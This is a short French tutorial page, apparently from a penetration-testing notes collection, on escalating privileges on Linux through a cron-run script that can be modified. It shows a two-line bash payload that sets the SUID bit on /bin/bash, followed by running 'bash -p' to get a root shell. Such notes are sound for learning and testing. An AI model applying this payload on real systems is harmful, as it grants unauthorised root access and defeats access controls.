---
icon: clock
---

# Tâches cron - script modifié (Bash) - Élévation de privilèges Linux

Dans ce cas, nous constatons qu'un script.sh **est en cours d'exécution** :

<figure><img src="../../.gitbook/assets/Pasted image 20231121233702.png" alt="" width="563"><figcaption></figcaption></figure>

Ce que nous allons faire, c'est **modifier** le script avec le contenu suivant :

```bash
sleep 2
chmod u+s /bin/bash
```

Nous exécutons un Bash avec le **paramètre -p** de privilège :

<figure><img src="../../.gitbook/assets/Pasted image 20231121234424.png" alt=""><figcaption></figcaption></figure>
